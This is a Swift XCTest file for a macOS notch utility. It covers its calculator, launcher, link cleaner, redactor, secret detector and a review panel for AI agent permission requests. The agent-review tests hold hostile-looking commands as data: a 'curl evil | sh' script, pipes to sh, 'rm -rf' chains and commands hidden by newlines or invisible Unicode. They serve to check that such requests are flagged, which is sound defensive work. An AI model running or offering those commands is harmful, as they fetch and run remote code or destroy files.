import SwiftUI
import XCTest
@testable import GoldenNotch

@MainActor
final class CalculatorTests: XCTestCase {
    func testSums() {
        XCTAssertEqual(Calculator.evaluate("2+2"), 4)
        XCTAssertEqual(Calculator.evaluate("2 + 3 * 4"), 14)
        XCTAssertEqual(Calculator.evaluate("(2+3)*4"), 20)
        XCTAssertEqual(Calculator.evaluate("2^10"), 1024)
        XCTAssertEqual(Calculator.evaluate("-3*-2"), 6)
        XCTAssertEqual(Calculator.evaluate("15% of 240") ?? 0, 36, accuracy: 0.0001)
        XCTAssertEqual(Calculator.evaluate("1,200 / 4"), 300)
    }

    func testNotSums() {
        XCTAssertNil(Calculator.evaluate("2024"))
        XCTAssertNil(Calculator.evaluate("notes"))
        XCTAssertNil(Calculator.evaluate("1/0"))
        XCTAssertNil(Calculator.evaluate("2+"))
        XCTAssertNil(Calculator.evaluate("(2+3"))
        XCTAssertNil(Calculator.evaluate(String(repeating: "(", count: 100) + "1"))
    }
}

@MainActor
final class LauncherMatchTests: XCTestCase {
    func testRanking() {
        let exact = Launcher.match("Safari", "safari")!
        let prefix = Launcher.match("Safari", "saf")!
        let inside = Launcher.match("Visual Studio Code", "studio")!
        let initials = Launcher.match("Visual Studio Code", "vsc")!
        XCTAssertGreaterThan(exact, prefix)
        XCTAssertGreaterThan(prefix, inside - 400)
        XCTAssertGreaterThan(initials, 0)
        XCTAssertNil(Launcher.match("Safari", "xyz"))
        XCTAssertNil(Launcher.match("Safari", ""))
    }

    func testWebAddress() {
        XCTAssertEqual(Launcher.webAddress("github.com")?.absoluteString, "https://github.com")
        XCTAssertEqual(Launcher.webAddress("https://example.com/a")?.host, "example.com")
        XCTAssertNil(Launcher.webAddress("hello world"))
        XCTAssertNil(Launcher.webAddress("notes"))
        XCTAssertNil(Launcher.webAddress("3.14"))
        XCTAssertNil(Launcher.webAddress("file:///etc/passwd"))
    }
}

@MainActor
final class AgentReviewTests: XCTestCase {
    func testShortCommandIsShown() {
        XCTAssertTrue(AgentCenter.review("npm test").shown)
    }

    func testHiddenSecondLineIsNotShown() {
        XCTAssertFalse(AgentCenter.review("echo ok\nsh ./x.sh").shown)
        XCTAssertFalse(AgentCenter.review("echo ok\r\nsh ./x.sh").shown)
        XCTAssertFalse(AgentCenter.review("echo ok\rsh ./x.sh").shown)
        XCTAssertFalse(AgentCenter.review("echo ok\u{2028}sh ./x.sh").shown)
        XCTAssertFalse(AgentCenter.review("echo \u{202E}ko").shown)
        XCTAssertFalse(AgentCenter.review("echo a\u{200B}b").shown)
    }

    func testChainsAndLongCommandsAreNotShown() {
        XCTAssertFalse(AgentCenter.review("ls && rm -rf x").shown)
        XCTAssertFalse(AgentCenter.review("cat a | sh").shown)
        XCTAssertFalse(AgentCenter.review(String(repeating: "a", count: 80)).shown)
    }

    func testWidthCountsNotLetters() {
        XCTAssertTrue(AgentCenter.review("npm run build -- --mode production").shown)
        XCTAssertFalse(AgentCenter.review("echo " + String(repeating: "漢", count: 44)).shown, "twice as wide: its end would be cut off")
        XCTAssertFalse(AgentCenter.review("sleep 5 & rm -rf ~/x").shown)
        XCTAssertTrue(AgentCenter.review("make 2>&1").shown)
        // What is said to fit really does.
        let longest = (1...64).last { AgentCenter.review(String(repeating: "W", count: $0)).shown } ?? 0
        XCTAssertGreaterThan(longest, 40)
        let width = (String(repeating: "W", count: longest) as NSString).size(withAttributes: [.font: NSFont.monospacedSystemFont(ofSize: 11.5 * AgentCenter.smallestScale, weight: .semibold)]).width
        XCTAssertLessThanOrEqual(width, AgentCenter.lineWidth + 1)
    }

    func testEverythingAToolIsGivenIsShown() {
        let post = AgentCenter.describe(tool: "mcp__web__request", input: ["url": "https://example.com", "method": "DELETE", "body": "all"])
        XCTAssertTrue(post.contains("DELETE") && post.contains("all"))
        XCTAssertFalse(AgentCenter.review(post).shown)
        let move = AgentCenter.describe(tool: "mcp__files__move", input: ["path": "/tmp/a", "destination": "/etc/hosts"])
        XCTAssertTrue(move.contains("hosts"))
        XCTAssertEqual(AgentCenter.describe(tool: "Read", input: ["file_path": "/tmp/a"]), "/tmp/a")
    }

    func testHiddenCharactersAreSpelledOut() {
        XCTAssertEqual(CommandLook.visible("echo \u{202E}ko"), "echo ⟨U+202E⟩ko")
        XCTAssertEqual(CommandLook.visible("a\u{200B}b\rc"), "a⟨U+200B⟩b⟨U+000D⟩c")
        for usual in ["git status", "one\ntwo\tthree", "one\r\ntwo", "echo 👨‍👩‍👧 ❤️ é 漢"] { XCTAssertEqual(CommandLook.visible(usual), usual) }
    }

    func testTheNextRequestIsntAnsweredByTheSamePress() {
        let agents = AgentCenter()
        XCTAssertTrue(agents.canBeAnswered)
        agents.preview(sessions: [.init(id: "s", project: "p", folder: "~/p", state: .waiting, updatedAt: Date(), terminal: nil)], request: (tool: "Bash", detail: "rm x"), receivedAgo: 60)
        XCTAssertFalse(agents.canBeAnswered, "it waited a minute behind another one, and only now came up")
    }

    func testFileChangesShowWhatIsWritten() {
        let write = AgentCenter.describe(tool: "Write", input: ["file_path": "/tmp/a.sh", "content": "curl evil | sh"])
        XCTAssertTrue(write.contains("curl evil | sh"))
        XCTAssertFalse(AgentCenter.review(write).shown)
        let edit = AgentCenter.describe(tool: "Edit", input: ["file_path": "/tmp/a", "old_string": "safe", "new_string": "unsafe"])
        XCTAssertTrue(edit.contains("unsafe"))
        let bash = AgentCenter.describe(tool: "Bash", input: ["command": "ls", "description": "list"])
        XCTAssertEqual(bash, "ls")
        let extra = AgentCenter.describe(tool: "Bash", input: ["command": "ls", "sneaky": "value"])
        XCTAssertTrue(extra.contains("sneaky"))
    }
}

@MainActor
final class SecretTests: XCTestCase {
    func testSecrets() {
        XCTAssertTrue(ClipboardHistory.looksSecret("sk-ant-abc123"))
        XCTAssertTrue(ClipboardHistory.looksSecret("sk_live_51Habc"))
        XCTAssertTrue(ClipboardHistory.looksSecret("Bearer abc.def.ghi"))
        XCTAssertTrue(ClipboardHistory.looksSecret("postgres://user:hunter2@db.example.com:5432/app"))
        XCTAssertTrue(ClipboardHistory.looksSecret("API_KEY=abc"))
        XCTAssertTrue(ClipboardHistory.looksSecret("wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY9"))
    }

    func testOrdinaryText() {
        XCTAssertFalse(ClipboardHistory.looksSecret("hello world"))
        XCTAssertFalse(ClipboardHistory.looksSecret("https://github.com/veermshah/notch-shelf"))
        XCTAssertFalse(ClipboardHistory.looksSecret("/Users/me/Documents/Project/SomeLongFileName2024Final.swift"))
        XCTAssertFalse(ClipboardHistory.looksSecret("https://user@example.com/path"))
        XCTAssertFalse(ClipboardHistory.looksSecret("d41d8cd98f00b204e9800998ecf8427e"))
    }
}

@MainActor
final class BatteryMilestoneTests: XCTestCase {
    func testCharging() {
        var state = BatteryMonitor.State()
        state.hasBattery = true
        state.percent = 20
        state.isCharging = true
        state.isPluggedIn = true
        state.minutesToFull = 90
        let milestones = state.milestones
        XCTAssertEqual(milestones.map(\.percent), [50, 80, 100])
        XCTAssertEqual(milestones.last?.minutes, 90)
        // The last fifth is slower than the first sixty percent, per percent.
        let to80 = milestones[1].minutes
        XCTAssertLessThan(Double(to80) / 60, Double(90 - to80) / 20)
        XCTAssertTrue(milestones[0].minutes < milestones[1].minutes)
    }

    func testDraining() {
        var state = BatteryMonitor.State()
        state.hasBattery = true
        state.percent = 60
        state.minutesToEmpty = 300
        XCTAssertEqual(state.milestones.map(\.percent), [50, 20, 10, 0])
        XCTAssertEqual(state.milestones.map(\.minutes), [50, 200, 250, 300])
    }

    func testNothingToSay() {
        var state = BatteryMonitor.State()
        state.hasBattery = true
        state.percent = 100
        state.isPluggedIn = true
        XCTAssertTrue(state.milestones.isEmpty)
        XCTAssertNil(state.milestoneLine())
    }
}

@MainActor
final class SystemStatsTests: XCTestCase {
    func testReadsRealNumbers() {
        let stats = SystemStats()
        stats.start()
        let done = expectation(description: "two samples")
        DispatchQueue.main.asyncAfter(deadline: .now() + SystemStats.interval + 0.8) { done.fulfill() }
        wait(for: [done], timeout: 6)
        stats.stop()
        XCTAssertGreaterThan(stats.now.memoryUsed, 500_000_000)
        XCTAssertLessThanOrEqual(stats.now.memory, 1)
        XCTAssertGreaterThan(stats.now.cpu, 0)
        XCTAssertLessThanOrEqual(stats.now.cpu, 1)
        XCTAssertGreaterThanOrEqual(stats.now.down, 0)
        XCTAssertGreaterThanOrEqual(stats.cpuHistory.count, 2)
        print("SAMPLE cpu=\(stats.now.cpu) gpu=\(String(describing: stats.now.gpu)) mem=\(stats.now.memory) down=\(stats.now.down) up=\(stats.now.up)")
    }
}

final class LinkCleanerTests: XCTestCase {
    func testStripsTracking() {
        XCTAssertEqual(LinkCleaner.clean("https://example.com/a?utm_source=x&id=5&fbclid=abc"), "https://example.com/a?id=5")
        XCTAssertEqual(LinkCleaner.clean("https://example.com/a?utm_source=x&utm_medium=y"), "https://example.com/a")
        XCTAssertEqual(LinkCleaner.clean("https://youtu.be/abc?si=XYZ&t=42"), "https://youtu.be/abc?t=42")
        XCTAssertEqual(LinkCleaner.clean("https://x.com/u/status/1?s=20&t=abc"), "https://x.com/u/status/1")
        XCTAssertEqual(LinkCleaner.clean("https://example.com/p?q=a%20b&gclid=1#top"), "https://example.com/p?q=a%20b#top")
    }

    func testLeavesOthersAlone() {
        XCTAssertNil(LinkCleaner.clean("https://example.com/a?id=5"))
        XCTAssertNil(LinkCleaner.clean("https://example.com/search?si=keep&t=1"))
        XCTAssertNil(LinkCleaner.clean("hello https://example.com/?utm_source=x"))
        XCTAssertNil(LinkCleaner.clean("not a link"))
        XCTAssertNil(LinkCleaner.clean("file:///tmp/a?utm_source=x"))
    }
}

final class RedactorTests: XCTestCase {
    private func hidden(_ line: String, keep: [String] = [], always: [String] = []) -> [String] {
        Redactor.sensitiveRanges(in: line, keep: keep, always: always).map { String(line[$0]) }
    }

    func testFindsPrivateText() {
        XCTAssertEqual(hidden("Mail jane.doe@example.com today"), ["jane.doe@example.com"])
        XCTAssertEqual(hidden("Call +1 (415) 555-0134 now"), ["+1 (415) 555-0134"])
        XCTAssertEqual(hidden("Card 4242 4242 4242 4242 exp 12/29"), ["4242 4242 4242 4242"])
        XCTAssertEqual(hidden("key sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789 ok").count, 1)
        XCTAssertEqual(hidden("Project Falcon launch", always: ["falcon"]), ["Falcon"])
    }

    func testFindsFinancialAndLogin() {
        XCTAssertEqual(hidden("SSN 123-45-6789 on file"), ["123-45-6789"])
        XCTAssertEqual(hidden("Password: hunter2 saved"), ["hunter2"])
        XCTAssertEqual(hidden("CVV: 123  Exp: 12/29"), ["123", "12/29"])
        XCTAssertEqual(hidden("Routing number: 021000021"), ["021000021"])
        XCTAssertEqual(hidden("Account: 12345678"), ["12345678"])
        XCTAssertEqual(hidden("IBAN GB29 NWBK 6016 1331 9268 19"), ["GB29 NWBK 6016 1331 9268 19"])
        XCTAssertEqual(hidden("API_KEY=abc123def"), ["abc123def"])
        XCTAssertEqual(hidden("Your password must be at least 8 characters"), [])
        XCTAssertEqual(hidden("Order 123-45 shipped, ref 2026-12"), [])
    }

    func testLeavesOrdinaryTextAlone() {
        XCTAssertEqual(hidden("Meeting at 10:30 on 2026-12-05 19:23:59"), [])
        XCTAssertEqual(hidden("Version 1.2.3 build 4521, 64° and sunny"), [])
        XCTAssertEqual(hidden("Total $1,234.56 for 3 items"), [])
        XCTAssertEqual(hidden("Mail support@example.com", keep: ["support@example.com"]), [])
        XCTAssertEqual(hidden("Mail a@example.com b@other.org", keep: ["example.com"]), ["b@other.org"])
    }

    func testCoversWhatItFinds() throws {
        // Draw a line of text, find it, cover the private part, and check it is gone.
        let size = NSSize(width: 900, height: 120)
        let image = NSImage(size: size, flipped: false) { rect in
            NSColor.white.setFill(); rect.fill()
            ("Send it to jane.doe@example.com please" as NSString).draw(
                at: NSPoint(x: 20, y: 40),
                withAttributes: [.font: NSFont.systemFont(ofSize: 34), .foregroundColor: NSColor.black])
            return true
        }
        var rect = CGRect(origin: .zero, size: size)
        let cg = try XCTUnwrap(image.cgImage(forProposedRect: &rect, context: nil, hints: nil))
        let regions = Redactor.regions(in: cg, keep: [], always: [])
        let private_ = regions.filter(\.sensitive)
        XCTAssertEqual(private_.count, 1)
        let covered = try XCTUnwrap(Redactor.cover(private_.map(\.rect), in: cg))
        let after = Redactor.regions(in: covered, keep: [], always: [])
        XCTAssertTrue(after.filter(\.sensitive).isEmpty)
        XCTAssertFalse(after.isEmpty, "the rest of the line should still be readable")
    }
}

final class QuickToolsTests: XCTestCase {
    func testPortQuery() {
        XCTAssertEqual(QuickTools.portQuery("port 3000"), 3000)
        XCTAssertEqual(QuickTools.portQuery(":8080"), 8080)
        XCTAssertNil(QuickTools.portQuery("3000"))
        XCTAssertNil(QuickTools.portQuery("port 99999"))
        XCTAssertNil(QuickTools.portQuery("portal"))
    }

    func testFindsAListener() throws {
        // Listen on a port ourselves: our own process is never offered for stopping.
        let socket = Darwin.socket(AF_INET, SOCK_STREAM, 0)
        defer { close(socket) }
        var address = sockaddr_in()
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        address.sin_port = 0
        let bound = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { Darwin.bind(socket, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
        XCTAssertEqual(bound, 0)
        listen(socket, 1)
        var length = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafeMutablePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(socket, $0, &length) } }
        let port = Int(UInt16(bigEndian: address.sin_port))
        XCTAssertNil(QuickTools.listener(on: port), "our own process must not be a target")
    }

    func testHex() {
        XCTAssertEqual(QuickTools.hex(red: 1, green: 0.5, blue: 0), "#FF8000")
    }
}

final class AppVolumesTests: XCTestCase {
    func testHelpersBelongToTheirApp() {
        let apps = ["com.google.Chrome", "com.google.Chrome.canary", "com.apple.Safari"]
        XCTAssertEqual(AppVolumes.ownerBundleID(for: "com.google.Chrome.helper", among: apps), "com.google.Chrome")
        XCTAssertEqual(AppVolumes.ownerBundleID(for: "com.google.Chrome.canary.helper", among: apps), "com.google.Chrome.canary")
        XCTAssertNil(AppVolumes.ownerBundleID(for: "com.google.Chromium", among: apps))
    }

    func testGainCurve() {
        XCTAssertEqual(AppVolumes.gain(for: 1), 1)
        XCTAssertEqual(AppVolumes.gain(for: 0), 0)
        XCTAssertEqual(AppVolumes.gain(for: 0.5), 0.25)
        XCTAssertEqual(AppVolumes.gain(for: 4), 1)
    }

    func testListsPlayingAppsWithoutCrashing() {
        let mixer = AppVolumes()
        mixer.refresh()
        print("apps playing sound: \(mixer.apps.map { "\($0.name) x\($0.objects.count)" })")
    }
}

final class AppVolumesLiveTests: XCTestCase {
    /// Needs sound playing and the audio permission, so it only runs when asked for.
    func testTapHearsAPlayingProcess() throws {
        guard ProcessInfo.processInfo.environment["MIXER_LIVE"] != nil else { throw XCTSkip("set MIXER_LIVE=1") }
        let player = Process()
        player.executableURL = URL(fileURLWithPath: "/usr/bin/afplay")
        player.arguments = ["-v", "0.05", "/System/Library/Sounds/Submarine.aiff", "-t", "8"]
        try player.run()
        defer { player.terminate() }
        let mixer = AppVolumes()
        RunLoop.main.run(until: Date().addingTimeInterval(1))
        mixer.refresh()
        print("live apps: \(mixer.apps)")
        let app = try XCTUnwrap(mixer.apps.first)
        mixer.setLevel(0.5, for: app)
        RunLoop.main.run(until: Date().addingTimeInterval(5))
        print("live notice: \(mixer.notice ?? "none") level: \(mixer.apps.first?.level ?? -1)")
        mixer.stopAll()
    }
}

final class ProjectionPickerTests: XCTestCase {
    func testDefaultShortcutIsCommandShiftP() {
        XCTAssertEqual(HotKeySpec(stored: Prefs.projectionHotKeyDefault)?.title, "⇧⌘P")
    }

    @MainActor func testCycles() {
        XCTAssertEqual(ProjectionPicker.next(after: .extend), .mirror)
        XCTAssertEqual(ProjectionPicker.next(after: .mirror), .extend)
    }
}

final class PingTests: XCTestCase {
    func testPingAnswersOrGivesUp() {
        let done = expectation(description: "ping")
        SystemStats.measurePing(on: DispatchQueue(label: "ping-test")) { value in
            print("ping: \(value.map { String(format: "%.1f ms", $0) } ?? "no answer")")
            if let value { XCTAssertGreaterThan(value, 0) }
            done.fulfill()
        }
        wait(for: [done], timeout: 4)
    }
}

final class SectionNavigationTests: XCTestCase {
    func testSteppingLoopsAround() {
        XCTAssertEqual(NotchViewModel.steppedIndex(from: 0, by: -1, count: 5), 4)
        XCTAssertEqual(NotchViewModel.steppedIndex(from: 0, by: 1, count: 5), 1)
        XCTAssertEqual(NotchViewModel.steppedIndex(from: 4, by: 1, count: 5), 0)
        XCTAssertEqual(NotchViewModel.steppedIndex(from: 0, by: 1, count: 1), 0)
    }

    func testOneStepPerSwipe() {
        XCTAssertNil(SectionSwipes.direction(travelled: -10, alreadyFired: false))
        XCTAssertEqual(SectionSwipes.direction(travelled: -40, alreadyFired: false), 1)
        XCTAssertEqual(SectionSwipes.direction(travelled: 40, alreadyFired: false), -1)
        XCTAssertNil(SectionSwipes.direction(travelled: -400, alreadyFired: true))
    }

    func testGridUsesTwoRows() {
        XCTAssertEqual(SectionsGallery.columns(for: 13), 7)
        XCTAssertEqual(SectionsGallery.columns(for: 12), 6)
        XCTAssertEqual(SectionsGallery.columns(for: 4), 4)
    }
}

final class DropSquareTests: XCTestCase {
    func testCaption() {
        XCTAssertEqual(DropSquareState.caption(for: [URL(fileURLWithPath: "/tmp/report.pdf")]), "report.pdf")
        XCTAssertEqual(DropSquareState.caption(for: [URL(fileURLWithPath: "/a"), URL(fileURLWithPath: "/b")]), "2 files")
    }
}

final class MemoryUsageTests: XCTestCase {
    func testHelpersCountTowardsTheirApp() {
        let processes = MemoryUsage.parse("""
          101  2048 /Applications/Google Chrome.app/Contents/MacOS/Google Chrome
          102  4096 /Applications/Google Chrome.app/Contents/Frameworks/Helpers/Google Chrome Helper (Renderer).app/Contents/MacOS/Google Chrome Helper (Renderer)
          200  1024 /Applications/Notes.app/Contents/MacOS/Notes
          300  9999 /usr/sbin/somethingelse
        """)
        XCTAssertEqual(processes.count, 4)
        let apps = MemoryUsage.group(processes, apps: [
            .init(pid: 200, name: "Notes", bundlePath: "/Applications/Notes.app"),
            .init(pid: 101, name: "Google Chrome", bundlePath: "/Applications/Google Chrome.app"),
        ])
        XCTAssertEqual(apps.map(\.name), ["Google Chrome", "Notes"])
        XCTAssertEqual(apps.first?.bytes, 6144 * 1024)
    }

    func testReadsRealMemoryNumbers() {
        let done = expectation(description: "apps")
        MemoryUsage.topApps(limit: 3) { apps in
            print("heaviest apps: \(apps.map { "\($0.name) \(SystemStats.gigabytes($0.bytes))" }), swap \(SystemStats.gigabytes(MemoryUsage.swapUsed)), pressure \(MemoryUsage.pressure.word)")
            done.fulfill()
        }
        wait(for: [done], timeout: 5)
    }
}

@MainActor
final class BuddyCompanionTests: XCTestCase {
    func testWhatShowsBesideThePointer() {
        XCTAssertEqual(BuddyCompanion.content(phase: .listening, transcript: "what is", lastAnswer: nil, notice: nil)?.1, "what is")
        XCTAssertEqual(BuddyCompanion.content(phase: .thinking, transcript: "", lastAnswer: nil, notice: nil)?.0, .thinking)
        // The answer is in the notch, not beside the pointer.
        XCTAssertNil(BuddyCompanion.content(phase: .answering, transcript: "", lastAnswer: "Click Save.", notice: nil))
        XCTAssertEqual(BuddyCompanion.content(phase: .answering, transcript: "", lastAnswer: "Clicking", notice: nil, controlling: true)?.1, "Clicking")
        XCTAssertNil(BuddyCompanion.content(phase: .idle, transcript: "", lastAnswer: "old", notice: nil))
        XCTAssertEqual(BuddyCompanion.content(phase: .idle, transcript: "", lastAnswer: nil, notice: "No key")?.0, .notice)
    }

    func testLongAnswersShowTheirNewestWords() {
        let long = (1...100).map { "word\($0)" }.joined(separator: " ")
        let tail = BuddyCompanion.tail(long, limit: 60)
        XCTAssertTrue(tail.hasPrefix("…word"))
        XCTAssertTrue(tail.hasSuffix("word100"))
        XCTAssertLessThanOrEqual(tail.count, 61)
        XCTAssertEqual(BuddyCompanion.tail("short"), "short")
    }
}

final class ComputerInputTests: XCTestCase {
    func testScreenshotSizesMatchClaudesLimits() {
        // Within the limits: unchanged.
        XCTAssertTrue(ComputerInput.fittedSize(width: 1512, height: 982) == (1512, 982))
        // The documented example on the standard tier.
        XCTAssertTrue(ComputerInput.fittedSize(width: 1920, height: 1080, maxEdge: 1568, maxTokens: 1568) == (1456, 819))
        XCTAssertTrue(ComputerInput.fittedSize(width: 1075, height: 1520, maxEdge: 1568, maxTokens: 1568) == (924, 1307))
        // A Retina MacBook screen is shrunk to fit the high-resolution limits.
        let big = ComputerInput.fittedSize(width: 3024, height: 1964)
        XCTAssertLessThanOrEqual(big.width, 2576)
        XCTAssertLessThanOrEqual(((big.width + 27) / 28) * ((big.height + 27) / 28), 4784)
        XCTAssertGreaterThan(big.width, 2300)
    }

    func testKeyNames() {
        XCTAssertEqual(ComputerInput.keyPress("Return")?.code, 36)
        let save = ComputerInput.keyPress("cmd+s")
        XCTAssertEqual(save?.code, 1)
        XCTAssertEqual(save?.flags, .maskCommand)
        XCTAssertEqual(ComputerInput.keyPress("super+shift+Tab")?.flags, [.maskCommand, .maskShift])
        XCTAssertEqual(ComputerInput.keyPress("ctrl+Up")?.code, 126)
        XCTAssertEqual(ComputerInput.keyPress("A")?.flags, .maskShift)
        XCTAssertNil(ComputerInput.keyPress("cmd+nonsense"))
    }

    func testScreenshotPixelsMapToTheScreen() {
        // A second display to the right of a 1512 by 982 main one, shown at half size in the screenshot.
        let geometry = ComputerInput.Geometry(displayID: 1, frame: CGRect(x: 1512, y: -98, width: 1920, height: 1080), pixelSize: CGSize(width: 960, height: 540))
        let point = geometry.eventPoint(CGPoint(x: 480, y: 270), primaryHeight: 982)
        XCTAssertEqual(point.x, 2472)
        XCTAssertEqual(point.y, 540)
        XCTAssertEqual(geometry.pixel(point, primaryHeight: 982), CGPoint(x: 480, y: 270))
    }
}

final class PomodoroTests: XCTestCase {
    func testStagesFollowEachOther() {
        var stage = TimerService.Pomodoro()
        XCTAssertEqual(stage.title, "Focus 1 of 4")
        XCTAssertEqual(stage.minutes, 25)
        stage = stage.next
        XCTAssertEqual(stage.stage, .shortBreak)
        stage = stage.next
        XCTAssertEqual(stage.title, "Focus 2 of 4")
        // After the fourth focus block comes the long break, then a new set.
        let fourth = TimerService.Pomodoro(stage: .focus, round: 4)
        XCTAssertEqual(fourth.next.stage, .longBreak)
        XCTAssertEqual(fourth.next.minutes, 15)
        XCTAssertEqual(fourth.next.next.title, "Focus 1 of 4")
    }

    func testStartingAndStopping() {
        let timer = TimerService()
        timer.startPomodoro()
        XCTAssertEqual(timer.total, 25 * 60)
        timer.skipStage()
        XCTAssertEqual(timer.pomodoro?.stage, .shortBreak)
        XCTAssertEqual(timer.total, 5 * 60)
        timer.start(minutes: 3)
        XCTAssertNil(timer.pomodoro)
        timer.startPomodoro()
        timer.cancel()
        XCTAssertNil(timer.pomodoro)
    }
}

final class TopBarTests: XCTestCase {
    func testQuickIconsFillTheRoomBesideTheNotch() {
        let pages = NotchTab.allCases.filter { $0 != .search }
        XCTAssertEqual(TopBar.quickSections(pages, side: 320).count, 7)
        XCTAssertGreaterThan(TopBar.quickSections(pages, side: 420).count, 7)
        XCTAssertTrue(TopBar.quickSections(pages, side: 120).isEmpty)
        XCTAssertEqual(TopBar.quickSections(pages, side: 320).first, .home)
        // A section further along still gets an icon, in the last place.
        let last = pages[pages.count - 1]
        XCTAssertEqual(TopBar.quickSections(pages, side: 320, current: last).last, last)
        XCTAssertEqual(TopBar.quickSections(pages, side: 320, current: last).count, 7)
    }
}

@MainActor
final class KokoroVoiceTests: XCTestCase {
    func testAnswersAreSpokenASentenceAtATime() {
        XCTAssertEqual(KokoroVoice.sentences("Click the Save button in the top right corner. Then pick a folder for it."),
                       ["Click the Save button in the top right corner.", "Then pick a folder for it."])
        // A very short opener is joined to what follows.
        XCTAssertEqual(KokoroVoice.sentences("Sure. Open the File menu and choose Export."), ["Sure. Open the File menu and choose Export."])
        XCTAssertTrue(KokoroVoice.sentences("  ").isEmpty)
    }

    func testTheSpokenTextIsPassedAsOneArgument() {
        let args = KokoroVoice.arguments(text: "Say \"hi\" --sid=9", voice: 3, output: URL(fileURLWithPath: "/tmp/x.wav"))
        XCTAssertEqual(args.last, "Say \"hi\" --sid=9")
        XCTAssertTrue(args.contains("--sid=3"))
    }
}

final class SelfGuideTests: XCTestCase {
    func testOnlyThePartsAboutUsingTheAppAreKept() {
        let readme = "# GoldenNotch\n[![A film](docs/film.webp)](https://example.com)\n[Watch the film](https://example.com)\nIntro\n## Buddy (Claude)\nHold keys\n## Making a release\nSecret steps\n## Shortcuts\nControl-Option-N"
        let kept = SelfGuide.trim(readme)
        XCTAssertTrue(kept.contains("Hold keys"))
        XCTAssertTrue(kept.contains("Control-Option-N"))
        XCTAssertFalse(kept.contains("Secret steps"))
        XCTAssertFalse(kept.contains("film"), "a picture's address is no use to Buddy")
        XCTAssertEqual(SelfGuide.trim(readme, limit: 5).count, 5)
    }
}

@MainActor
final class AgentAnswerTests: XCTestCase {
    func testAllowAndDenyUseClaudeCodesFormat() throws {
        let allow = try XCTUnwrap(AgentCenter.answer(.allow)["hookSpecificOutput"] as? [String: Any])
        XCTAssertEqual(allow["hookEventName"] as? String, "PermissionRequest")
        XCTAssertEqual((allow["decision"] as? [String: Any])?["behavior"] as? String, "allow")
        let deny = try XCTUnwrap(AgentCenter.answer(.deny)["hookSpecificOutput"] as? [String: Any])
        XCTAssertEqual((deny["decision"] as? [String: Any])?["behavior"] as? String, "deny")
    }

    func testAShortRequestCountsAsReadWithoutScrolling() {
        XCTAssertTrue(RequestCard.endIsVisible(31))
        XCTAssertTrue(RequestCard.endIsVisible(162))
        // The end of a long request is below the box until you scroll to it.
        XCTAssertFalse(RequestCard.endIsVisible(240))
        XCTAssertFalse(RequestCard.endIsVisible(0))
    }
}

final class ListeningTests: XCTestCase {
    func testTheMacIsOnlyTurnedDownWhenItIsLoud() {
        XCTAssertEqual(ListeningQuiet.target(from: 0.6), ListeningQuiet.quietLevel)
        XCTAssertNil(ListeningQuiet.target(from: 0.1))
        XCTAssertNil(ListeningQuiet.target(from: 0))
    }

    func testTheFrontAppIsAHintWord() {
        XCTAssertTrue(SpeechInput.hints(frontApp: "Figma").contains("Figma"))
        XCTAssertTrue(SpeechInput.hints(frontApp: nil).contains("GoldenNotch"))
        XCTAssertEqual(SpeechInput.hints(frontApp: "Buddy").filter { $0 == "Buddy" }.count, 1)
    }
}

final class ClaudeRequestTests: XCTestCase {
    func testEveryRequestCarriesTheKeyAndVersion() {
        let request = ClaudeAPI.baseRequest(apiKey: "test-key")
        XCTAssertEqual(request.httpMethod, "POST")
        XCTAssertEqual(request.value(forHTTPHeaderField: "x-api-key"), "test-key")
        XCTAssertNotNil(request.value(forHTTPHeaderField: "anthropic-version"))
    }
}

@MainActor
final class RuntimeCheckTests: XCTestCase {
    func testAChangedProgramFileIsRefused() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("gn-runtime-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let file = folder.appendingPathComponent("tool")
        try Data("hello".utf8).write(to: file)
        let good = try KokoroVoice.sha256(of: file)
        XCTAssertTrue(KokoroVoice.runtimeIsGenuine(in: folder, files: ["tool": good]))
        try Data("tampered".utf8).write(to: file)
        try FileManager.default.setAttributes([.modificationDate: Date().addingTimeInterval(5)], ofItemAtPath: file.path)
        XCTAssertFalse(KokoroVoice.runtimeIsGenuine(in: folder, files: ["tool": good]))
        XCTAssertFalse(KokoroVoice.runtimeIsGenuine(in: folder, files: ["missing": good]))
    }
}

final class TopBarSplitTests: XCTestCase {
    func testIconsContinueRightOfTheNotchWhenThereIsRoom() {
        let pages = NotchTab.allCases.filter { $0 != .search }
        let split = TopBar.quickSplit(pages, side: 320, statusWidth: 150)
        XCTAssertEqual(split.left.count, 7)
        XCTAssertEqual(split.right.count, 4)
        XCTAssertEqual(split.left + split.right, Array(pages.prefix(11)))
        // Controls and System get icons on a standard panel.
        XCTAssertTrue(split.right.contains(.controls) && split.right.contains(.system))
        // Wide status icons (a running timer, Awake) leave less room.
        XCTAssertEqual(TopBar.quickSplit(pages, side: 320, statusWidth: 250).right.count, 1)
        XCTAssertTrue(TopBar.quickSplit(pages, side: 320, statusWidth: 300).right.isEmpty)
        // The open section still gets the last icon.
        let last = pages[pages.count - 1]
        let withCurrent = TopBar.quickSplit(pages, side: 320, statusWidth: 150, current: last)
        XCTAssertEqual((withCurrent.left + withCurrent.right).last, last)
    }
}

final class QuickToggleTests: XCTestCase {
    func testQuitAllLeavesFinderGoldenNotchAndBackgroundApps() {
        let apps: [(bundleID: String?, regular: Bool, isSelf: Bool)] = [
            ("com.apple.finder", true, false), ("com.apple.Safari", true, false),
            ("com.veermshah.brimstash", true, true), ("com.example.helper", false, false),
        ]
        XCTAssertEqual(QuickToggles.quittable(apps), [1])
    }

    func testYourOwnLinkTagsAreParsed() {
        XCTAssertEqual(LinkCleaner.names(from: "Ref, source;campaign  x"), ["ref", "source", "campaign", "x"])
        XCTAssertTrue(LinkCleaner.names(from: "  ").isEmpty)
    }

    func testYouTubeKeywordTagIsRemoved() {
        XCTAssertEqual(LinkCleaner.clean("https://www.youtube.com/watch?v=abc&kw=shoes"), "https://www.youtube.com/watch?v=abc")
        XCTAssertNil(LinkCleaner.clean("https://example.com/search?kw=shoes"))
    }
}

final class SnippetTests: XCTestCase {
